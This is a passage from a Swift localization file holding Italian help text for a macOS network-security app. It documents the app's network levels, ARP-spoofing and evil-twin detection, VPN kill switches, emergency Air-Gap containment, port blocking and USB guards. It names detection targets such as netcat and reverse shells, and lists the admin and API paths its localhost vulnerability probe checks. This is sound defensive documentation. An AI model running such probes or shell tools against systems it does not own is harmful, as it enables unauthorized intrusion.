// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.23 (build 263).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// Italian (it) content for `RoamSwitchKnowledgeBase`.
// Translated from the English source (`RoamSwitchKnowledgeBaseContent_en.swift`).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsIt() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "Specifica completa delle funzionalità e architettura di RoamSwitch",
            featuresIntro: "Come funziona ogni funzione di sicurezza di RoamSwitch, con le sue impostazioni predefinite e i suoi limiti.",
            alertsTitle: "Catalogo di avvisi e notifiche di RoamSwitch",
            alertsIntro: "Ogni banner di notifica, avviso e finestra di emergenza mostrati da RoamSwitch, con la relativa causa, la difesa automatica attivata e le azioni consigliate passo per passo.",
            settingsTitle: "Guida alle impostazioni e all'uso di RoamSwitch",
            settingsIntro: "Istruzioni passo per passo per ogni impostazione, interruttore, lista consentiti e criterio di RoamSwitch.",
            troubleshootingTitle: "Risoluzione dei problemi e domande frequenti di RoamSwitch",
            troubleshootingIntro: "Risposte ufficiali su domande frequenti, permessi e approvazioni, configurazione di Homebrew / ClamAV / blueutil, falsi positivi e il design della privacy.",
            summary: "Riepilogo",
            overview: "Panoramica",
            detailsHeading: "Dettagli e cause",
            adviceHeading: "Cosa fare",
            recommendation: "Consiglio",
            bestPractice: "Buona pratica",
            advice: "Suggerimento"
        )
    }

    static func contentIt() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresItNetwork())
        list.append(contentsOf: featuresItMalware())
        list.append(contentsOf: featuresItAudit())
        list.append(contentsOf: alertsItNetwork())
        list.append(contentsOf: alertsItMalware())
        list.append(contentsOf: settingsIt())
        list.append(contentsOf: troubleshootingItSetup())
        list.append(contentsOf: troubleshootingItOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresItNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "Cambio automatico della sicurezza di rete e filtro pacchetti PF (3 livelli)",
                summary: "Confronta l'indirizzo MAC del gateway della rete attuale con le reti registrate e applica automaticamente il livello di protezione di quella rete. Le reti non registrate ricevono il livello di Protezione predefinita fuori sede (inizialmente Blocco massimo). Disponibile nell'edizione gratuita.",
                details: """
                • 🟢 Attendibile (Aperta - Sbloccata): ad esempio a casa. Firewall disattivato; servizi di condivisione (SSH / SMB / Condivisione schermo) e AirDrop consentiti.
                • 🟡 Protezione standard (Firewall e furtività): ad esempio al lavoro o in tethering. Il firewall di macOS blocca tutte le connessioni in entrata e la modalità invisibile è attiva. Non risponde ai ping (richieste echo ICMP) dall'esterno, tranne attraverso il tunnel Tailscale. A differenza del blocco massimo, Condivisione file, Condivisione schermo e Login remoto (SSH) restano attivi, ma nessun altro dispositivo può usarli. Imposta una rete su 🟢 Attendibile se vuoi accettare connessioni o rispondere al ping.
                • 🔴 Blocco massimo (Condivisione bloccata e AirDrop disattivati): bar, Wi-Fi pubblico, reti non registrate. Tutto il traffico in entrata viene bloccato, le connessioni in entrata a Condivisione file e Condivisione schermo vengono rifiutate (i servizi restano attivi), AirDrop viene disattivato. Non risponde ai ping (richieste echo ICMP) dall'esterno, tranne attraverso il tunnel Tailscale. Il login remoto (SSH) resta attivo; il firewall rifiuta le connessioni da altri computer.
                • Come decide: a un cambio di rete legge l'indirizzo MAC del gateway e lo confronta con le reti registrate. Gli eventi di percorso che non cambiano il gateway (rinnovo DHCP, roaming Wi-Fi) non attivano una rivalutazione completa.
                • Dettagli interni: l'helper privilegiato `RoamSwitchHelper` (via XPC) gestisce un'ancora `pfctl` dedicata, così i pacchetti vengono scartati a livello di kernel.
                • Override manuale: da Override manuale puoi scegliere, per livello, Fino alla disconnessione (Consigliato), Per 1 ora, Per 4 ore, o Fino all'annullamento manuale (vedi set_manual_override).
                • Abbassamento in base allo stato di questo Mac (Pro, attivo di default): anche su una rete registrata come «Attendibile (Aperta)», il livello resta su «Protezione standard» finché su questo Mac è registrato un indizio di compromissione. Un indizio è un record di gravità high o superiore di ransomware (file esca, entropia), della minaccia runtime collegata a XProtect, degli honeytoken delle credenziali, delle credenziali del browser, delle reverse shell, del registratore di esecuzione dei processi o delle voci di avvio automatico (LaunchAgent/Daemon, file di avvio della shell e simili), avvenuto nelle ultime 6 ore (la finestra è regolabile da 1 a 72 ore con `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N`). Un record chiuso da una persona con «rilascia» o «consenti» non conta. Non contano nemmeno i record di ARP, impostazioni di rete, forza bruta SSH, anomalie di porta e ClickFix, perché non sono una compromissione di questo Mac. Il livello scende solo fino a «Protezione standard», mai a blocco massimo; un override manuale e un Air-Gap non vengono modificati. Il controllo si ripete ogni minuto e a ogni nuovo record; si riceve una notifica quando il livello scende e una quando viene ripristinato. «Verificato (ripristina fiducia)» nel menu ignora tutti gli indizi precedenti a quel momento e ripristina subito il livello. Si disattiva con «Mantieni le reti attendibili su «Protezione standard» in presenza di indizi di compromissione (Pro)» nel menu.
                • Notifica del cambio: quando il livello di protezione cambia (impostato a mano, blocco massimo compreso), una notifica indica il livello precedente e quello nuovo e il motivo (a mano, rete registrata, rete non registrata, nessuna rete), e resta nella cronologia notifiche. Riapplicare lo stesso livello, e il primo livello dopo l'avvio, non ne generano. L'abbassamento e il ripristino in base allo stato di questo Mac hanno una notifica propria, sopra.
                """,
                recommendation: "Registra la tua casa e altri uffici sicuri tramite «Registra rete attuale», e lascia che il Blocco massimo si applichi automaticamente altrove."
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "Apprendimento della cronologia di rete e rilevamento di gemello malvagio (Wi-Fi simile) (Pro)",
                summary: "Apprende, solo su questo Mac, quali indirizzi MAC del gateway ha usato ogni SSID Wi-Fi, e avvisa di un possibile gemello malvagio (punto di accesso falso) quando ti unisci a un SSID sconosciuto il cui nome somiglia in modo sospetto a una rete già usata.",
                details: """
                • Cosa viene appreso: per ogni SSID, gli indirizzi MAC del gateway osservati (fino a 8 per SSID, per il Wi-Fi mesh), salvati in `~/Library/Application Support/RoamSwitch/network_history.json`. Fino a 200 SSID, eliminando prima i più vecchi. Nulla viene inviato fuori dal dispositivo.
                • Test di somiglianza: distanza di modifica (Levenshtein) senza distinzione tra maiuscole e minuscole. I nomi più corti di 6 caratteri sono esenti, e la distanza consentita cresce lentamente con la lunghezza (1-2 caratteri), così SSID generici predefiniti come «ASUS» o «TP-Link_5G» che coincidono per caso non lo attivano mai.
                • Controllo dei falsi positivi: lo stesso hardware gateway che trasmette un secondo SSID (rete ospiti, router rinominato) non viene segnalato. Un SSID noto osservato con un nuovo MAC del gateway (router sostituito) viene registrato ma non allerta mai da solo.
                • Mentre viene rilevato lo spoofing ARP, l'osservazione viene saltata, così il MAC di un attaccante non viene mai appreso come legittimo.
                • L'avviso è un allarme in tempo reale, inviato in Pro. La cronologia appresa è disponibile tramite lo strumento MCP `get_network_history`.
                • macOS non fornisce il nome della rete Wi-Fi (SSID) a un’app senza il permesso dei Servizi di localizzazione. Senza il nome, il rilevamento di falsi access point con nome simile non funziona. Il menu mostra «connesso (nome non disponibile)» e il tipo di cifratura viene controllato comunque senza il nome. La voce di menu spiega il motivo e, se vuoi, permette di richiedere il permesso dei Servizi di localizzazione (RoamSwitch non legge la posizione del Mac).
                """,
                recommendation: "Se ricevi questo avviso, non inserire credenziali su quel Wi-Fi e verifica il vero nome e la posizione della rete. Un tunnel VPN (feat_vpn_tunnel) è la contromisura più affidabile."
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "Rilevamento di ARP spoofing (impersonificazione di rete) e blocco automatico (Pro)",
                summary: "Rileva l'ARP spoofing, in cui un attaccante sulla stessa rete si spaccia per il router per intercettare o manomettere il traffico (attacco man-in-the-middle). Sulle reti con Blocco massimo taglia subito la rete; sugli altri livelli notifica soltanto e lascia la decisione a te.",
                details: """
                • Rilevamento: l'indirizzo IP del gateway predefinito resta invariato mentre il suo indirizzo MAC cambia improvvisamente. Oltre agli eventi di cambio rete, un sondaggio dedicato ogni 15 secondi rileva anche attacchi che iniziano a sessione già avviata.
                • Risposta: su una rete con Blocco massimo, contenimento Air-Gap immediato (feat_airgap_containment). Su reti Attendibili o Bilanciate, solo notifica, e puoi attivare il contenimento da «Monitoraggio porte e dispositivi» con «Spoofing ARP rilevato — interrompi ora tutta la rete». Questo evita falsi allarmi da riavvii del router o roaming mesh, ed evita che un singolo pacchetto ARP falsificato venga usato come arma per provocare un'interruzione autoinflitta.
                • Predefinito: la voce di menu «Blocco automatico al rilevamento di ARP spoofing (impersonificazione di rete) (Pro)» si attiva automaticamente alla prima attivazione di una licenza Pro (set_pro_default_guards).
                • Ruolo: questa è la risposta successiva al fatto. La prevenzione è affidata al blocco ARP/NDP del gateway (feat_gateway_arp_lock) e al tunnel VPN (feat_vpn_tunnel).
                • Gli incidenti vengono registrati nella cronologia degli incidenti (feat_containment_incident_timeline) come MITRE ATT&CK T1557.
                """,
                recommendation: "Tienila attiva. Per una protezione MITM più forte aggiungi il tunnel VPN; per la prevenzione senza infrastruttura aggiuntiva aggiungi il blocco ARP/NDP del gateway."
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "Blocco ARP/NDP del gateway (Preventivo) (Pro)",
                summary: "Quando ti unisci a una rete non attendibile, blocca gli indirizzi MAC del gateway, del router IPv6 e di qualsiasi server DNS sul link locale come voci statiche della cache dei vicini, prevenendo gli attacchi man-in-the-middle da spoofing ARP/NDP prima che inizino. Disattivato per impostazione predefinita.",
                details: """
                • Attivazione: «Monitoraggio porte e dispositivi» → «Blocca ARP/NDP del gateway sulle reti non attendibili (preventivo) (Pro)».
                • Funzionamento: alla connessione vengono lette le MAC attuali e l'helper le blocca come voci permanenti con `arp -s` / `ndp -s`. Il kernel ignora poi le risposte ARP falsificate e gli annunci dei vicini per quegli IP.
                • Ambito: solo questi tre tipi di voci. Nulla viene bloccato sulle reti Attendibili (aperte), così un riavvio del router domestico non interrompe mai la connessione. I blocchi vengono cancellati e ricreati a ogni cambio di rete.
                • Limite (fiducia al primo utilizzo): viene attendibile il primo MAC osservato, quindi un attaccante già presente prima della connessione potrebbe far bloccare il proprio MAC. Se non puoi accettare questo presupposto, usa il tunnel VPN.
                • Si riflette nel punto «Blocco ARP del gateway (difesa preventiva da MITM)» dell'audit di sicurezza del Mac.
                """,
                recommendation: "Una buona difesa MITM leggera quando una VPN non è praticabile. Può essere combinata con il tunnel VPN (la VPN è la difesa principale, questo un complemento)."
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "Tunnel VPN (WireGuard / Tailscale, con kill switch) (Pro)",
                summary: "Attiva automaticamente un tunnel cifrato sulle reti non attendibili così gli attacchi man-in-the-middle vedono solo testo cifrato. Scegli WireGuard (file di configurazione) o Tailscale (exit node) come backend. Non dipende dall'integrità del livello 2 (ARP/NDP), rendendolo la difesa anti-MITM principale. Non richiede il permesso Network Extension.",
                details: """
                • Backend: «Monitoraggio porte e dispositivi» → «Tunnel VPN (anti-MITM su reti non attendibili) (Pro)» → «Backend», poi scegli WireGuard o Tailscale. Funziona solo il backend selezionato.
                • WireGuard: richiede `wireguard-tools` di Homebrew (`brew install wireguard-tools`). Importa una configurazione con «Importa config WireGuard (.conf)…». Fornisci tu la configurazione (Mullvad, IVPN, Proton VPN, un tuo server, il tuo datore di lavoro); RoamSwitch non fornisce server VPN.
                • Kill switch di WireGuard: pf applica «block drop all» con eccezioni solo per lo, l'interfaccia del tunnel, l'handshake UDP verso l'endpoint, DHCP e ICMP. Nulla trapela in chiaro mentre il tunnel è giù.
                • `DNS` nel file di configurazione: se è impostato, con la VPN connessa si usa quel DNS e non il DNS sicuro della protezione dalle minacce DNS. Alla disconnessione, il DNS torna automaticamente a quanto previsto dalle impostazioni della protezione dalle minacce DNS. Con una configurazione senza `DNS`, il DNS sicuro resta in uso.
                • Tailscale: per chi usa già Tailscale. RoamSwitch non lo installa né effettua l'accesso; legge `tailscale status` ed esegue `tailscale set --exit-node=<nodo>`. È richiesto un exit node (tutto il traffico passa da lì). Un exit node offline è mostrato nella riga di stato. Se si ferma mentre è in uso, ricevi una sola notifica e la VPN non viene disconnessa. Se è stato rimosso perché offline, RoamSwitch si riconnette automaticamente quando torna online.
                • Si può usare solo la CLI di Tailscale di Homebrew: `brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`. Le app Tailscale (la versione App Store e l'app dal sito di Tailscale) non possono essere pilotate con `tailscale set` dall'esterno dell'app; scegli allora l'exit node nell'app Tailscale, mentre RoamSwitch gestisce solo la visualizzazione dello stato e il kill switch.
                • Kill switch di Tailscale (disattivato per impostazione predefinita, opzionale): pf lascia passare solo lo, l'utun di Tailscale, il CGNAT 100.64.0.0/10, il DNS, STUN 3478, 41641, TCP 443 verso qualsiasi destinazione (usato anche da DERP), DHCP e ICMP. Meno rigoroso di WireGuard («difficile da far trapelare» anziché a tenuta stagna), e su alcune reti può interferire con la connettività di Tailscale stessa, per questo è opzionale. HTTPS e DNS non sono bloccati e possono uscire dalla VPN. Se usi un tuo server Headscale, fallo ascoltare sulla porta 443. Con un’altra porta, Tailscale non riesce più a connettersi se viene riavviato mentre il kill switch è attivo. In tal caso scegli «Disconnetti», poi connettiti di nuovo.
                • Automatico: il tunnel/exit node si attiva sulle reti non attendibili, si disattiva su quelle attendibili. Dopo aver scelto “Disconnetti”, WireGuard resta fermo finché non cambi rete o scegli “Connetti ora”. Se la licenza non è più valida, il tunnel e il kill switch vengono disattivati, con una notifica, quando cambi rete o scegli “Disconnetti”. Disattivando la licenza, la VPN connessa da RoamSwitch e il kill switch vengono disattivati subito.
                """,
                recommendation: "La protezione più efficace se usi spesso il Wi-Fi pubblico. Utenti Tailscale: installa la CLI e scegli il backend Tailscale più un exit node. Altrimenti `brew install wireguard-tools` con il file `.conf` del tuo provider VPN è la via più semplice."
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "Contenimento di emergenza Air-Gap (interruzione totale della rete, Wi-Fi disattivato, rete di sicurezza per il ripristino automatico)",
                summary: "Il contenimento di emergenza condiviso usato quando viene rilevata una minaccia grave (ransomware, rilevamento malware da XProtect, spoofing ARP, ClickFix). Blocca tutto il traffico in entrata e in uscita. Interrompe anche le connessioni già aperte. Per i trigger a bassa affidabilità (come ClickFix), la rete torna automaticamente entro 10 minuti al massimo, anche dopo un crash o un riavvio. I trigger ad alta affidabilità (file esca del ransomware, rilevamento XProtect, spoofing ARP su una rete con Blocco massimo, contenimento ARP avviato con «Interrompi ora tutta la rete» dall'avviso di spoofing) non si riaprono mai da soli: dopo fino a 1 ora di interruzione totale passano a una modalità ridotta che continua a bloccare le nuove connessioni in uscita.",
                details: """
                • Come: l'helper privilegiato carica pf con «block drop all» (eccetto il loopback) e lo rilegge per confermare. Anche il traffico in uscita viene tagliato, il che impedisce l'esfiltrazione di chiavi o dati verso un server C2. Se l'applicazione fallisce, viene ritentata fino a 3 volte (8 secondi di timeout ciascuna); se fallisce ancora, mostra «Interruzione automatica della rete non riuscita» e chiede di disconnettersi manualmente. Non dichiara mai un isolamento che non sia reale.
                • Wi-Fi disattivato: pf scarta solo i pacchetti mentre l'adattatore resta associato, quindi il contenimento per spoofing ARP, ransomware e XProtect disattiva anche il Wi-Fi stesso tramite `networksetup` (attivo per impostazione predefinita; impostazione interna `RoamSwitch.AirGapAutoWiFiKillEnabled`). Il contenimento ClickFix non disattiva il Wi-Fi.
                • Rilascio: rilasciare dalla finestra di emergenza o dalla notifica rimuove il blocco pf e riattiva il Wi-Fi. La voce della barra dei menu «Rimuovi isolamento Air-Gap» è sempre disponibile, anche nella versione gratuita e anche se una licenza Pro scade durante l'incidente. Le notifiche sullo stato dell'isolamento (avviato, ridotto, rimosso, non riuscito) arrivano anche agli utenti gratuiti; gli avvisi di rilevamento restano Pro.
                • Rete di sicurezza: se nessuno lo rilascia (anche dopo un crash dell'app o un riavvio del Mac), un timer lato helper agisce in base all'affidabilità del trigger. Bassa affidabilità (ClickFix, euristiche generiche, un Air-Gap manuale semplice senza avviso): l'Air-Gap viene rilasciato forzatamente dopo 10 minuti e il Wi-Fi viene ripristinato. Alta affidabilità (file esca del ransomware, rilevamento XProtect, spoofing ARP su una rete con Blocco massimo, contenimento ARP avviato con «Interrompi ora tutta la rete» dall'avviso di spoofing): Air-Gap completo fino a 1 ora, poi modalità ridotta. In modalità ridotta le nuove connessioni in uscita (tranne DHCP) restano bloccate, ma il Wi-Fi viene riacceso così puoi vedere a quale rete sei collegato; non si apre mai a tempo. L'isolamento dovuto a un file esca del ransomware o a un rilevamento XProtect resta finché non lo rilasci. L'isolamento dovuto allo spoofing ARP termina quando lo rilasci o una nuova verifica conferma che la causa è scomparsa. La nuova verifica inizia circa 10 minuti dopo il blocco totale e, se la causa risulta scomparsa, rimuove l'isolamento senza attendere il limite di 1 ora (come nell'edizione Linux); finché la radio Wi-Fi è spenta la cache ARP non è leggibile, quindi la verifica avviene quando la modalità ridotta riaccende la radio. Per il contenimento ARP la nuova verifica legge la cache ARP (solo finché manca la voce del gateway, invia prima una richiesta ARP sul collegamento, che l'isolamento non blocca perché non è traffico IP) e considera risolta la causa solo se il MAC attendibile del gateway compare in 3 verifiche consecutive distribuite su almeno 60 secondi (un MAC diverso, una voce assente o incompleta, un MAC duplicato o una cache illeggibile azzerano il conteggio). Le connessioni già aperte vengono interrotte quando l'Air-Gap si attiva e di nuovo al passaggio alla modalità ridotta.
                • Porta di avvio: subito dopo l'avvio, prima che l'app applichi la sua politica, è in vigore una porta pf a rifiuto predefinito; si rilascia da sola dopo al massimo 90 secondi.
                """,
                recommendation: "Quando il contenimento si attiva, leggi prima la notifica, chiudi le app sospette ed esegui una scansione prima di rilasciarlo. Se sai che è un falso positivo, rilascialo subito."
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "Blocco automatico delle porte di ascolto sconosciute e isolamento dei server di sviluppo (Pro)",
                summary: "Monitora ogni porta TCP in ascolto e, quando un eseguibile prima non esposto inizia improvvisamente ad ascoltare su 0.0.0.0, blocca l'accesso a quella porta dalla LAN. I server di sviluppo e i server AI locali possono anche essere isolati su 127.0.0.1 con un clic.",
                details: """
                • Monitoraggio: le porte in ascolto vengono analizzate ogni 2 secondi (ogni 5 secondi quando libproc non restituisce nulla e l'analisi ripiega su lsof). L'identità è il percorso dell'eseguibile, così un'app nota che cambia solo numero di porta non lo attiva. Lo stato subito dopo l'attivazione viene catturato come base di riferimento.
                • Blocco automatico: quando un eseguibile sconosciuto inizia a esporre una porta, pf blocca solo l'accesso esterno (il Mac stesso e localhost possono continuare a usarla). Questo intercetta una backdoor impiantata da un exploit zero-day senza conoscere la famiglia del malware.
                • Esclusi: i demoni di sistema firmati da Apple sotto `/System/Library` o `/usr/libexec` (ad esempio rapportd, necessario per Handoff, AirPlay, AirDrop). Gli strumenti generici sotto `/usr/bin`, come `/usr/bin/python3` o `/usr/bin/nc`, vengono comunque segnalati.
                • Servizi rischiosi: identifica servizi spesso esposti senza autenticazione, come Redis (6379), MongoDB (27017), Memcached (11211), Elasticsearch (9200), VNC (5900), e server AI locali come Ollama (11434), LM Studio (1234), Gradio (7860) e vLLM (8000).
                • Isolamento dei server di sviluppo: apri la porta da «Porte esposte pubblicamente» e scegli «🛡️ Audit sicurezza porta…» → «Isola porta» per limitarla a 127.0.0.1 (Pro).
                • Falsi positivi: consenti in modo permanente con il pulsante «Consenti» della notifica o dalla schermata di audit delle porte. Disattivare questa protezione (o una licenza scaduta) rilascia tutti i blocchi creati.
                • Rimozione automatica: Quando una porta bloccata automaticamente risulta in ascolto solo su 127.0.0.1 (solo questa macchina) per due controlli di fila, il blocco viene rimosso automaticamente e registrato nella cronologia notifiche. Se viene esposta di nuovo alla rete, viene bloccata di nuovo. Una porta bloccata a mano non viene mai rimossa.
                • Predefinito: si attiva automaticamente alla prima attivazione di Pro. La cronologia degli incidenti è disponibile tramite lo strumento MCP `get_port_anomaly_incidents`.
                """,
                recommendation: "Vincola i tuoi server di sviluppo e gli LLM locali a `127.0.0.1` (ad esempio `OLLAMA_HOST=127.0.0.1 ollama serve`, `npm run dev -- -H 127.0.0.1`)."
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "Verifica attiva delle vulnerabilità — disattivata per impostazione predefinita",
                summary: "Per i servizi rilevati su questo stesso Mac (127.0.0.1), verifica con sonde minime di sola lettura se rispondono davvero senza autenticazione. Disattivata per impostazione predefinita; richiede attivazione esplicita e una conferma a ogni esecuzione.",
                details: """
                • Attivazione: «Monitoraggio porte e dispositivi» → «Verifica attiva delle vulnerabilità». Questo sblocca solo il pulsante «Esegui verifica attiva» nella schermata di audit delle porte; non invia nulla di propria iniziativa, e ogni esecuzione chiede prima «Inviare la richiesta di verifica?».
                • Solo verso 127.0.0.1: non viene mai inviato nulla a un altro host.
                • Accesso non autenticato: sonde singole, a breve timeout e non distruttive verso Redis (PING), Memcached (stats) e MongoDB (listDatabases).
                • Server di sviluppo generici: verifica configurazioni CORS errate (Origin riflesso con credenziali), path traversal, redirect aperti, XSS riflesso (viene inviata via GET una stringa innocua senza script per verificare se è scritta nella pagina senza escape) e SSRF (un server che richiede un URL che gli viene passato, anche se punta a una porta in ascolto nostra su questa macchina).
                • Corrispondenza con CVE note: per Redis / Memcached raggiungibili senza autenticazione, la versione viene letta con una query non distruttiva e confrontata con intervalli di versione di CVE note. Non vengono inviati payload di exploit.
                • Per le porte dei server di sviluppo (127.0.0.1) controlla anche se una pagina di amministrazione o un'API risponde senza login (sonda webvuln-unauth-admin). Senza cookie né credenziali invia un GET a ciascuno di 7 percorsi fissi (/admin, /api/admin, /api/users, /api/v1/users, /api/v1/user, /actuator/env, /swagger-ui/index.html) e segnala solo se la risposta è 200 e contiene dati (un array JSON non vuoto, un oggetto JSON che non è un errore, una pagina HTML con una tabella di utenti o Swagger UI). Non vengono segnalati una pagina di login, un reindirizzamento, un guscio SPA e {"error":"unauthorized"}. Non prova mai ad accedere, non indovina e non fa fuzzing. Gli effetti collaterali dichiarati sono tracce nei log del bersaglio e un certo numero di richieste. Serve a trovare le app che nascondono solo un menu nel browser e non verificano l'autorizzazione sul server.
                • Disponibile anche come strumento MCP `run_active_vuln_scan` (le sue sonde vanno solo verso localhost).
                • Nel risultato dello strumento MCP, un rilevamento il cui controllo era stato giudicato senza problemi in un'esecuzione precedente riporta `previouslySafeAt` (l'ora di quell'esecuzione). Non prova che una correzione sia stata annullata, perché un altro programma sulla stessa porta appare allo stesso modo.
                """,
                recommendation: "Attivala solo quando vuoi verificare se Redis, Docker, un LLM locale o simili in esecuzione sul tuo stesso Mac sono davvero raggiungibili senza autenticazione."
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "Scansione supplementare nmap NSE (livello aggiuntivo per la verifica attiva delle vulnerabilità)",
                summary: "Quando è attiva anche la verifica attiva delle vulnerabilità, esegue gli script NSE della categoria «safe» del nmap installato nel sistema sulle porte esposte per aggiungere una copertura di protocolli che le sonde proprie di questo prodotto non hanno (chiavi host SSH, banner SMTP, ecc.). Il risultato è un giudizio proprio di nmap, non riverificato in modo indipendente da questo prodotto.",
                details: """
                • Incluso automaticamente: viene eseguito automaticamente quando «Verifica attiva delle vulnerabilità (verifica attiva della raggiungibilità)» è attiva, senza un'impostazione separata per questo. nmap non viene mai installato automaticamente — questo ha effetto solo se è già installato nel sistema (ad esempio tramite Homebrew); altrimenti non fa nulla.
                • Selezione degli script: `safe and not broadcast and not external`. La sola categoria «safe» non basta — gli script `broadcast` interrogano l'intera LAN tramite multicast/broadcast, non solo l'host di destinazione, e gli script `external` (ad es. `vulners.nse`) inviano effettivamente il servizio/la versione rilevati a terze parti come vulners.com. Entrambi contraddicono il principio di progettazione di questo prodotto di toccare solo 127.0.0.1 e mai altri host o server esterni, quindi vengono esclusi.
                • Timeout: 15 secondi per script (`--script-timeout 15s`). Alcuni script «safe» possono essere eseguiti indefinitamente contro API HTTP non standard, sottraendo risultati alle altre porte senza questo limite.
                • Ambito: le stesse porte già confermate aperte utilizzate dalla verifica attiva delle vulnerabilità stessa.
                """,
                recommendation: "Considera i risultati di nmap come informazioni di riferimento — esamina il contenuto e agisci solo se effettivamente pertinente."
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "Protezione fisica della porta da USB non autorizzato / BadUSB (Approvazione tastiera e analisi del ritmo di digitazione) (Pro)",
                summary: "Quando viene collegata una tastiera USB sconosciuta o un cavo modificato (Rubber Ducky, O.MG Cable, Flipper Zero e simili), i tasti premuti da quel dispositivo vengono bloccati finché non lo approvi, impedendo l'iniezione automatizzata di comandi. Analizza anche gli intervalli di digitazione e avvisa quando sembrano scriptati.",
                details: """
                • Rilevamento: IOHIDManager individua le nuove tastiere in tempo reale. La tastiera integrata viene attendibile automaticamente.
                • Blocco: il dispositivo non approvato viene acquisito in modo esclusivo (seize di IOHIDDevice), così solo i tasti premuti su quel dispositivo non raggiungono il sistema; le altre tastiere continuano a funzionare. Solo se l'acquisizione fallisce si ricorre a un blocco tramite CGEventTap, che richiede il permesso Accessibilità.
                • Approvazione: una finestra in primo piano offre «Fidati e consenti» o «Rifiuta e mantieni bloccato». Le tastiere consentite vengono aggiunte alla lista consentiti.
                • Analisi del ritmo di digitazione: mentre è bloccato, gli intervalli di digitazione del dispositivo continuano a essere misurati. Dopo almeno 5 intervalli, una media di 12 ms o meno, oppure di 45 ms o meno con un'uniformità molto elevata (coefficiente di variazione di 0,35 o inferiore), genera un avviso «mostra segni di digitazione scriptata». Questo cattura una velocità e una regolarità meccaniche che nessun umano produce, solo come prova supplementare; non cambia la decisione di blocco.
                • Disattivata per impostazione predefinita. Attivala con «Monitoraggio porte e dispositivi» → «Protezione fisica della porta da USB non autorizzato / BadUSB (Pro)»; gestisci la lista consentiti in «Impostazioni protezione USB / BadUSB…». Quando la attivi, macOS chiede l'autorizzazione «Monitoraggio input». Senza di essa, una tastiera appena collegata non viene rilevata.
                """,
                recommendation: "Se usi tastiere esterne, registra solo quelle che hai collegato tu stesso con «Fidati e consenti». Rifiuta e scollega sempre un dispositivo che attiva l'avviso di digitazione scriptata."
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "Blocco automatico di archiviazione USB non autorizzata e scansione automatica ClamAV (Pro)",
                summary: "Un'unità USB o un disco esterno non presente nella lista consentiti non viene montato finché non rispondi se consentirlo o espellerlo (se l'estensione di sistema non è in esecuzione, viene montato in sola lettura). I dispositivi consentiti sono utilizzabili con il permesso configurato fin dal collegamento e vengono scansionati con ClamAV in background.",
                details: """
                • Monitoraggio: DiskArbitration rileva istantaneamente i montaggi di volumi esterni/rimovibili.
                • Dispositivi non registrati: una finestra di dialogo offre «Consenti lettura-scrittura», «Consenti in sola lettura» o «Espelli». Il dispositivo non viene montato finché non rispondi (se l'estensione di sistema non è in esecuzione, viene rimontato in sola lettura). Espelli smonta ed espelle immediatamente.
                • Dispositivi consentiti: il permesso della lista consentiti (Sola lettura / Lettura-scrittura) viene applicato al momento del collegamento, e la scansione ClamAV viene eseguita in background mentre il dispositivo resta utilizzabile. Solo un dispositivo la cui identità hardware è diversa da quella consentita resta in sola lettura fino al termine della scansione.
                • Infezione: se viene trovato malware, il volume viene espulso automaticamente e viene inviato un avviso urgente.
                • Unità riformattate: se l'UUID del volume cambia ma l'identità hardware, incluso il numero di serie, corrisponde, l'approvazione viene mantenuta (il solo ID produttore/prodotto non conta mai come corrispondenza).
                • Ambito: copre l'esfiltrazione di dati e i payload dannosi tramite archiviazione. I dispositivi BadUSB di tipo HID che si fingono tastiere sono gestiti da feat_usb_keyboard_guard.
                """,
                recommendation: "Aggiungi alla lista consentiti solo le unità USB che usi per lavoro, e preferisci il permesso Sola lettura sui Mac che gestiscono dati sensibili."
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "Spegnimento automatico del Bluetooth sulle reti non attendibili (Pro)",
                summary: "Quando ti unisci a una rete fuori sede dove si applica il Blocco massimo, il Bluetooth viene disattivato automaticamente per ridurre l'esposizione ad accoppiamenti non richiesti e attacchi BLE, e viene ripristinato quando torni su una rete attendibile.",
                details: """
                • Strumento: macOS non offre un'API pubblica per attivare/disattivare l'alimentazione del Bluetooth, quindi RoamSwitch usa lo strumento open source Homebrew `blueutil` (`brew install blueutil`). Se manca, il menu mostra istruzioni di installazione.
                • Ripristino: il Bluetooth viene riattivato su una rete attendibile solo se era attivo subito prima che RoamSwitch lo disattivasse; una scelta fatta da te fuori sede non viene annullata.
                • Disattivata per impostazione predefinita: molte persone usano AirPods e simili nei bar, quindi interrompere silenziosamente l'audio non sarebbe gradito. Opzionale.
                • Se in seguito blueutil non viene più trovato, la protezione non fa nulla. Il menu mostra «blueutil non trovato, quindi è fermo» e viene inviata una notifica.
                """,
                recommendation: "Se non usi accessori Bluetooth fuori sede, attivala per evitare la scansione radio e gli accoppiamenti non richiesti."
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "Rilevamento delle connessioni periodiche (Pro, disattivato di default)",
